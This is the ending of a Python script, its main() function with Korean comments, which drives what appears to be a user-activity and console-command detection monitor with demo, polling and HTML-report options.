    ap.add_argument("--once", action="store_true", help="1회 수집 (기본값, --watch 없음)")
    ap.add_argument("--demo", action="store_true", help="가상 시나리오로 탐지 결과 표시")
    ap.add_argument("--watch", type=int, metavar="SEC", help="SEC초 간격 폴링 갱신 (새로 발견된 행에 (신규) 표시)")
    ap.add_argument("--html", type=str, metavar="PATH", help="HTML 리포트 저장 경로")
    ap.add_argument("--no-color", action="store_true")
    args = ap.parse_args()
    color = sys.stdout.isatty() and not args.no_color

    prev_counter: Counter = Counter()
    refresh = 0
    while True:
        users, activities = build_demo() if args.demo else build_real()
        refresh += 1
        new_count = 0
        if args.watch and not args.demo:
            if refresh == 1:
                prev_counter = Counter(_activity_key(a) for a in activities)  # 기준 기록
            else:
                prev_counter, new_count = mark_new_activities(activities, prev_counter)
                # cmd 콘솔 명령은 화면에 나타난 직후 수집되므로 신규 발견 시각을 실행 추정 시각으로 쓴다.
                # (히스토리 backlog는 실제시각을 로그에서 확인한 경우만 표시하고 나머지는 UNKNOWN_TIME 유지)
                for a in activities:
                    if a.is_new and a.kind == "콘솔(cmd)" and a.time == UNKNOWN_TIME:
                        a.time = datetime.now().strftime("%m-%d %H:%M:%S")
        render(users, activities, demo=args.demo, color=color,
               refresh=refresh if args.watch else 0, new_count=new_count)
        if args.html:
            write_html(users, activities, args.demo, Path(args.html))
        if not args.watch:
            break
        print(f"\n{args.watch}초 후 갱신... (Ctrl+C 종료)")
        try:
            time.sleep(args.watch)
        except KeyboardInterrupt:
            break
        clear()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
